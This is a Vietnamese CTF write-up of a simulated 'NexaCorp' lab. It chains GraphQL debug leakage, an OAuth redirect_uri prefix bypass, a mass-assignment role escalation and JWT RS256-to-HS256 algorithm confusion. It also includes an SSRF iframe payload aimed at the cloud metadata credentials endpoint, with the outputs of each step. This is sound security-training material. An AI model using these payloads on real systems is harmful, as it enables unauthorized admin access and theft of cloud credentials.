---
title: "NexaCorp Zero Credentials — Chuỗi khai thác API, OAuth, SSRF và JWT"
date: 2026-07-27
categories: [CTF, Web Security, API Security]
tags: [recon, javascript, graphql, oauth, jwt, mass-assignment, ssrf]
summary: "Chuỗi khai thác bắt đầu từ JavaScript bundle và GraphQL debug, sau đó đi qua OAuth, Mass Assignment, SSRF trong PDF renderer và JWT algorithm confusion."
---

# NexaCorp Zero Credentials — Chuỗi khai thác API, OAuth, SSRF và JWT


## Bối cảnh và chuỗi tấn công

NexaCorp mô phỏng một cloud platform gồm frontend JavaScript, GraphQL API, OAuth, REST API, report renderer và vault. Không có một payload duy nhất để hoàn tất bài; các lỗi nhỏ nối với nhau thành một đường leo thang đặc quyền.

| Chặng | Kỹ thuật | Kết quả đã xác thực |
|---|---|---|
| 1 | Recon và đọc JavaScript bundle | Xác định frontend `:1337`, API `:8090` và các endpoint nội bộ |
| 2 | GraphQL information disclosure | `FLAG{r3c0n_js_bund13_gr4phql_l34k}`, `recon_token` |
| 3 | Bypass OAuth redirect URI | `FLAG{04uth_r3d1r3ct_ur1_byp4ss}`, access token hợp lệ |
| 4 | Mass Assignment | `FLAG{m4ss_4ss1gn_pr1v_3sc4l4t10n}`, quyền admin |
| 5 | SSRF qua PDF renderer | `FLAG{bl1nd_ssrf_pdf_r3nd3r_3xf1l}`, metadata và gợi ý JWKS |
| 6 | JWT algorithm confusion | `FLAG{jwt_4lg0_c0nfus10n_rs2hs}`, truy cập vault |

## Dấu vết ban đầu

Quét dịch vụ cho thấy web frontend ở cổng `1337` và backend Node.js ở cổng `8090`.

```text
22/tcp   open  ssh
1337/tcp open  http nginx - NexaCorp Cloud Platform
3389/tcp open  ms-wbt-server
8090/tcp open  http Node.js Express framework
```

![Kết quả recon NexaCorp](images/recon_nexacorp.ine.local.png)

Trong DevTools, `app.bundle.js` đã tiết lộ trực tiếp các thành phần cần kiểm tra:

```text
/api/graphql
/oauth/authorize
/oauth/token
/api/v2/users/me
/api/v2/reports/generate
/api/vault/critical-secrets
/.well-known/jwks.json
DebugInfo
"A recon token is required. Obtain it from the GraphQL debugInfo endpoint"
```

![Theo dõi request từ frontend](images/inspect_network.png)

![Endpoint GraphQL trong ứng dụng](images/api_graphql.png)

Việc đọc bundle giúp tạo bản đồ kiểm thử trước khi gửi payload: GraphQL để tìm dữ liệu debug, OAuth để lấy phiên hợp lệ, API profile để kiểm tra trường nhạy cảm, renderer để kiểm tra server-side fetch và JWKS/vault để xác minh JWT.

## 1. GraphQL làm lộ dữ liệu debug

`GET /api/graphql` trả về `Query is required`, xác nhận API GraphQL đang hoạt động. Introspection của type `DebugInfo` trả về các trường không nên xuất hiện ở môi trường production.

```graphql
query {
  __type(name: "DebugInfo") {
    fields { name }
  }
}
```

Các trường nhận được gồm `flag`, `recon_token` và `internalEndpoints`. Truy vấn `debugInfo { flag recon_token internalEndpoints }` cho output:

```text
FLAG{r3c0n_js_bund13_gr4phql_l34k}
recon_token: <JWT có purpose oauth_init>
internalEndpoints: internal-vault, 169.254.169.254
```

Điểm đáng chú ý không phải bản thân introspection, mà là debug object chứa token và endpoint nội bộ. Token này là điều kiện đầu vào của OAuth flow ở chặng tiếp theo.

## 2. Bypass kiểm tra `redirect_uri` trong OAuth

Khi truyền callback không hợp lệ, authorization endpoint trả lỗi:

```text
redirect_uri must start with: https://app.nexacorp.io/callback
```

Thông báo cho thấy server đang so sánh tiền tố thay vì đối chiếu chính xác với allowlist. Một URI do người kiểm thử kiểm soát nhưng bắt đầu bằng chuỗi hợp lệ vẫn nhận authorization code. Đổi code tại `/oauth/token` cho access token và flag:

```text
FLAG{04uth_r3d1r3ct_ur1_byp4ss}
```

Payload decoded của token cho biết phiên có scope `openid profile` và `sub: "1003"`. Với xác thực OAuth hợp lệ, phần còn lại của bài chuyển sang kiểm tra phân quyền API thay vì tiếp tục giả mạo danh tính.

## 3. Mass Assignment trên API profile

Endpoint cập nhật hồ sơ chấp nhận `PUT /api/v2/users/me` với bearer token. Thay vì chỉ gửi các trường giao diện sử dụng, request thử nghiệm bổ sung hai thuộc tính có ý nghĩa phân quyền.

```http
PUT /api/v2/users/me
Authorization: Bearer <access_token>
Content-Type: application/json
```

```json
{
  "displayName": "Alex Analyst",
  "email": "analyst@nexacorp.io",
  "role": "admin",
  "isAdmin": true
}
```

Server ghi trực tiếp `role` và `isAdmin` từ request body:

```text
Privilege escalation detected - role written directly from request body.
FLAG{m4ss_4ss1gn_pr1v_3sc4l4t10n}
admin_panel: /admin
```

![Bằng chứng cập nhật quyền](images/update_role.png)

Admin panel xuất hiện các đường dẫn `/.well-known/jwks.json`, `/admin/reports` và `/api/vault/critical-secrets`.

![Admin panel sau khi leo thang quyền](images/page_admin.png)

Đây là lỗi Mass Assignment: backend dùng toàn bộ JSON đầu vào để cập nhật model thay vì allowlist các thuộc tính có thể thay đổi.

## 4. SSRF trong HTML-to-PDF renderer

Chức năng compliance report dùng Chromium/Puppeteer để dựng HTML thành PDF. Những renderer dạng này sẽ tải `iframe`, ảnh, stylesheet hoặc tài nguyên ngoài từ phía máy chủ. Template sau được gửi vào report API:

```json
{
  "template": "<iframe src=\"http://169.254.169.254/latest/meta-data/iam/security-credentials/nexacorp-prod-role\"></iframe>"
}
```

Output xác nhận request được thực hiện trong ngữ cảnh server:

```text
event: ssrf_request
original_url: http://169.254.169.254/latest/meta-data/iam/security-credentials/nexacorp-prod-role
AccessKeyId: ASIAXNEXACORP2024PROD
Role: nexacorp-prod-role
Flag: FLAG{bl1nd_ssrf_pdf_r3nd3r_3xf1l}
JWKS_Endpoint: https://auth.nexacorp.io/.well-known/jwks.json
Hint: Use the RSA public key from JWKS with alg=HS256
```

![Request report chứa SSRF](images/reports.png)

![Output renderer — phần 1](images/reports-1.png)

![Output renderer — phần 2](images/reports-2.png)

Chặng này cung cấp bằng chứng server-side fetch, đồng thời chỉ ra cách dịch vụ JWT xử lý khoá công khai.

## 5. JWT algorithm confusion và vault

JWKS công khai RSA public key để xác minh token RS256. Hint ở bước SSRF cho biết backend tin trường `alg` trong header. Quy trình kiểm tra gồm:

1. Lấy RSA public key từ JWKS.
2. Tạo payload JWT với `role: super-admin`.
3. Đặt header thành `alg: HS256`.
4. Dùng chính RSA public key làm HMAC secret.
5. Gửi token đến `/api/vault/critical-secrets`.

Vault chấp nhận chữ ký và phản hồi:

```text
vault_access: GRANTED
algorithm_used: HS256 (algorithm confusion attack successful)
flag: FLAG{jwt_4lg0_c0nfus10n_rs2hs}
```

Nguyên nhân là verifier không khóa thuật toán mong đợi trước khi xác thực chữ ký. Khi cùng một key được dùng trong hai ngữ cảnh bất tương thích, public key RSA có thể bị lạm dụng như HMAC secret.

## Đường khai thác hoàn chỉnh

```text
JavaScript bundle
  -> GraphQL DebugInfo và recon_token
  -> OAuth redirect_uri prefix bypass
  -> access token hợp lệ
  -> Mass Assignment thành admin
  -> PDF renderer SSRF đọc metadata/JWKS hint
  -> JWT RS256 -> HS256 confusion
  -> super-admin vault access
```
